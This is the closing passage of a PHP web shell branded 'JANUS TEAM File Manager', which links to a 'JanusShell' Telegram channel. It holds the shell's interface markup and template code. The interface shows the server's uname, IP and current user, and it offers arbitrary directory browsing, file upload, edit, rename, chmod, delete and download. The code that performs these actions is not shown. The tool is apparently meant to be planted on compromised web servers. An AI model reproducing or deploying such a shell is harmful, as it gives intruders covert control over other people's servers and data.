.modal .m-url{font-family:'Consolas',monospace;font-size:11px;color:var(--muted);background:var(--bg);border:1px solid var(--border);padding:12px;border-radius:8px;word-break:break-all;margin:12px 0 20px;max-height:110px;overflow:auto}
.modal .m-note{font-size:11px;color:var(--muted);text-align:center;margin-bottom:16px}
.modal .m-actions{display:flex;gap:10px;justify-content:center}
.modal .m-btn{padding:10px 22px;border-radius:8px;font-size:12px;font-family:inherit;font-weight:500;cursor:pointer;text-decoration:none;display:inline-flex;align-items:center;gap:6px;border:1px solid var(--border);background:var(--bg);color:var(--text);transition:all .15s}
.modal .m-btn:hover{background:var(--border)}
.modal .m-btn.open{background:var(--accent);border-color:var(--accent);color:#fff}
.modal .m-btn.open:hover{background:var(--accent2)}
@media(max-width:768px){
.sysbar{padding:6px 10px;gap:6px;flex-direction:column}
.sysbar .si{width:100%;padding:6px 10px}
.sysbar .si .lbl{padding-top:1px;font-size:9px}
.sysbar .si .val{font-size:11px}
.topbar{height:56px;padding:0 12px;gap:8px}
.logo{width:34px;height:34px}
.brand-label{font-size:14px;letter-spacing:1.5px}
.brand-sub{display:none}
.brand-dir{max-width:90px;font-size:10px}
.topbar .user{display:none}
.tg-btn{padding:6px 10px;font-size:11px}
.tg-btn span{display:none}
.tg-btn svg{width:18px;height:18px}
.toolbar{padding:8px 12px;gap:6px}
.tool-btn{padding:7px 10px;font-size:11px}
.limit-info{display:none}
.file-chip{max-width:140px}
.pathbar{padding:8px 12px}
.list-head{display:none}
.list-row{display:flex;flex-wrap:wrap;padding:12px;gap:8px;align-items:center}
.cell-icon{flex-shrink:0}
.cell-icon svg{width:26px;height:26px}
.cell-name{flex:1 1 auto;min-width:0;font-size:13px}
.cell-type,.cell-perm{display:none}
.cell-size{order:2;flex-shrink:0;font-size:10px;padding:2px 8px;background:rgba(59,130,246,.12);border:1px solid rgba(59,130,246,.25);border-radius:10px;color:var(--accent)}
.cell-actions{width:100%;padding-left:34px;order:3;justify-content:flex-start}
.statusbar{padding:0 12px;gap:10px;font-size:10px}
.statusbar .item:not(:first-child):not(:last-child){display:none}
.modal{padding:22px 20px}
.modal .m-actions{flex-direction:column}
.modal .m-btn{width:100%;justify-content:center}
}
</style>
</head>
<body>
<div class="shell">
<div class="sysbar">
<div class="si uname" title="<?php echo htmlspecialchars($__uname);?>"><span class="lbl">UNAME</span><span class="val"><?php echo htmlspecialchars($__uname);?></span></div>
<div class="si ip" title="<?php echo htmlspecialchars($__sip);?>"><span class="lbl">SERVER IP</span><span class="val"><?php echo htmlspecialchars($__sip);?></span></div>
</div>
<div class="topbar">
<div class="brand">
<div class="logo"><img src="https://i.imageupload.app/13879311f681239baf02.jpeg" alt="JANUS"></div>
<div class="brand-text"><span class="brand-label">JANUS TEAM</span><span class="brand-sub">File Manager</span></div>
<span class="brand-dir" title="<?php echo htmlspecialchars($currentDir);?>"><?php echo htmlspecialchars($shortDir);?></span>
</div>
<div class="topbar-spacer"></div>
<a href="https://t.me/JanusShell" target="_blank" class="tg-btn" title="Join Telegram Channel">
<svg viewBox="0 0 24 24"><path d="M11.944 0A12 12 0 0 0 0 12a12 12 0 0 0 12 12 12 12 0 0 0 12-12A12 12 0 0 0 12 0a12 12 0 0 0-.056 0zm4.962 7.224c.1-.002.321.023.465.14a.506.506 0 0 1 .171.325c.016.093.036.306.02.472-.18 1.898-.962 6.502-1.36 8.627-.168.9-.499 1.201-.82 1.23-.696.065-1.225-.46-1.9-.902-1.056-.693-1.653-1.124-2.678-1.8-1.185-.78-.417-1.21.258-1.91.177-.184 3.247-2.977 3.307-3.23.007-.032.014-.15-.056-.212s-.174-.041-.249-.024c-.106.024-1.793 1.14-5.061 3.345-.48.33-.913.49-1.302.48-.428-.008-1.252-.241-1.865-.44-.752-.245-1.349-.374-1.297-.789.027-.216.325-.437.893-.663 3.498-1.524 5.83-2.529 6.998-3.014 3.332-1.386 4.025-1.627 4.476-1.635z"/></svg>
<span>Telegram Channel</span>
</a>
<div class="user">👤 <b><?php echo htmlspecialchars($whoami);?></b></div>
</div>
<?php if($upError):?><div class="notice error">⚠ <?php echo htmlspecialchars($upError);?></div><?php endif;?>
<div class="toolbar">
<form method="post" enctype="multipart/form-data" id="uploadForm" style="display:flex;gap:8px;align-items:center;flex-wrap:wrap">
<input type="hidden" name="jc" value="<?php echo htmlspecialchars($CSRF);?>">
<label class="tool-btn" for="file-upload"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" y1="3" x2="12" y2="15"/></svg>Choose</label>
<input type="file" name="file" id="file-upload" style="display:none">
<span class="file-chip" id="fileChip" style="display:none"><span class="nm" id="fileChipName"></span><span class="clr" onclick="clearFile()" title="Remove">✕</span></span>
<button class="tool-btn primary" name="upload" type="submit" value="1" id="uploadBtn"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" y1="3" x2="12" y2="15"/></svg>Upload</button>
</form>
<a class="tool-btn" href="?dir=<?php echo urlencode($__sd);?>"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><polyline points="9 22 9 12 15 12 15 22"/></svg>Home</a>
<a class="tool-btn" href="?action=create_file&dir=<?php echo urlencode($currentDir);?>"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/><line x1="12" y1="18" x2="12" y2="12"/><line x1="9" y1="15" x2="15" y2="15"/></svg>File</a>
<a class="tool-btn" href="?action=create_folder&dir=<?php echo urlencode($currentDir);?>"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 2h9a2 2 0 0 1 2 2z"/><line x1="12" y1="11" x2="12" y2="17"/><line x1="9" y1="14" x2="15" y2="14"/></svg>Folder</a>
<div class="limit-info">Max: <?php echo _s($__max);?></div>
</div>
<div class="pathbar">
<a class="nav-btn" href="?dir=<?php echo urlencode(dirname($currentDir));?>" title="Up"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="18 15 12 9 6 15"/></svg></a>
<a class="nav-btn" href="?dir=<?php echo urlencode($currentDir);?>" title="Refresh"><svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="23 4 23 10 17 10"/><path d="M20.49 15a9 9 0 1 1-2.12-9.36L23 10"/></svg></a>
<div class="path-input" id="pathInput">📁 <?php echo _crumbs($currentDir);?></div>
</div>
<div class="list-wrap">
<div class="list-head"><div></div><div>Name</div><div>Type</div><div>Size</div><div>Perms</div><div style="text-align:right">Actions</div></div>
<?php if(empty($files)):?>
<div class="empty"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 2h9a2 2 0 0 1 2 2z"/></svg><div>This folder is empty</div></div>
<?php else:foreach($files as$file):$path=$currentDir.'/'.$file;$isDir=is_dir($path);$sz=$isDir?'-':_s(@filesize($path));$pm=_perm($path);$ico=_ico($file,$isDir);$viewUrl='?action=view&file='.urlencode($file).'&dir='.urlencode($currentDir);?>
<div class="list-row">
<div class="cell-icon"><?php echo $ico;?></div>
<div class="cell-name"><?php if($isDir):?><a href="?dir=<?php echo urlencode($path);?>"><?php echo htmlspecialchars($file);?></a><?php else:?><a href="<?php echo $viewUrl;?>"><?php echo htmlspecialchars($file);?></a><?php endif;?></div>
<div class="cell-type"><?php echo $isDir?'Folder':'File';?></div>
<div class="cell-size"><?php echo $sz;?></div>
<div class="cell-perm"><?php echo htmlspecialchars($pm);?></div>
<div class="cell-actions">
<?php if(!$isDir):?>
<a class="act-btn download" href="?action=download&file=<?php echo urlencode($file);?>&dir=<?php echo urlencode($currentDir);?>" title="Download"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg></a>
<a class="act-btn edit" href="?action=edit&file=<?php echo urlencode($file);?>&dir=<?php echo urlencode($currentDir);?>" title="Edit"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M11 4H4a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2v-7"/><path d="M18.5 2.5a2.121 2.121 0 0 1 3 3L12 15l-4 1 1-4 9.5-9.5z"/></svg></a>
<a class="act-btn rename" href="?action=rename&file=<?php echo urlencode($file);?>&dir=<?php echo urlencode($currentDir);?>" title="Rename"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 20h9"/><path d="M16.5 3.5a2.121 2.121 0 0 1 3 3L7 19l-4 1 1-4L16.5 3.5z"/></svg></a>
<a class="act-btn chmod" href="?action=chmod&file=<?php echo urlencode($file);?>&dir=<?php echo urlencode($currentDir);?>" title="Permissions"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg></a>
<a class="act-btn delete" onclick="return confirm('Delete file?')" href="?action=delete&file=<?php echo urlencode($file);?>&dir=<?php echo urlencode($currentDir);?>" title="Delete"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="3 6 5 6 21 6"/><path d="M19 6v14a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V6m3 0V4a2 2 0 0 1 2-2h4a2 2 0 0 1 2 2v2"/><line x1="10" y1="11" x2="10" y2="17"/><line x1="14" y1="11" x2="14" y2="17"/></svg></a>
<?php else:?><span class="no-actions">—</span><?php endif;?>
</div>
</div>
<?php endforeach;endif;?>
</div>
<div class="statusbar">
<div class="item">📦 <span class="v"><?php echo count($files);?></span> items</div>
<div class="item">📂 <span class="v"><?php echo htmlspecialchars($shortDir);?></span></div>
<div class="item" style="margin-left:auto">👤 <span class="v"><?php echo htmlspecialchars($whoami);?></span></div>
</div>
</div>
<?php if($upNotice):?>
<div class="modal-overlay" id="uploadModal">
<div class="modal">
<div class="m-icon">✅</div>
<h3>File uploaded successfully</h3>
<div class="m-file"><?php echo htmlspecialchars($upNotice['n']);?></div>
<?php if(!empty($upNotice['u'])):?>
<div class="m-url"><?php echo htmlspecialchars($upNotice['u']);?></div>
<div class="m-actions"><button class="m-btn" onclick="document.getElementById('uploadModal').remove()">Not now</button><a class="m-btn open" href="<?php echo htmlspecialchars($upNotice['u']);?>" target="_blank" rel="noopener" onclick="setTimeout(()=>document.getElementById('uploadModal').remove(),150)">🔗 Open File</a></div>
<?php else:?>
<div class="m-note">File saved but outside webroot — no direct URL available.</div>
<div class="m-actions"><button class="m-btn" onclick="document.getElementById('uploadModal').remove()">OK</button></div>
<?php endif;?>
</div>
</div>
<?php endif;?>
<script>
(function(){
var fi=document.getElementById('file-upload');var chip=document.getElementById('fileChip');var chipName=document.getElementById('fileChipName');var btn=document.getElementById('uploadBtn');
if(!fi)return;
function showChip(name){chipName.textContent=name;chip.style.display='inline-flex';btn.style.opacity='1';btn.style.pointerEvents='auto';}
function hideChip(){chip.style.display='none';chipName.textContent='';}
window.clearFile=function(){fi.value='';hideChip();btn.style.opacity='0.5';btn.style.pointerEvents='none';};
fi.addEventListener('change',function(){var f=fi.files&&fi.files[0];if(!f){hideChip();btn.style.opacity='0.5';btn.style.pointerEvents='none';return;}showChip(f.name+' ('+(f.size>1048576?(f.size/1048576).toFixed(2)+' MB':(f.size/1024).toFixed(1)+' KB')+')');});
if(!fi.files||!fi.files[0]){btn.style.opacity='0.5';btn.style.pointerEvents='none';}
})();
</script>
</body>
</html>
<?php
ob_end_flush();
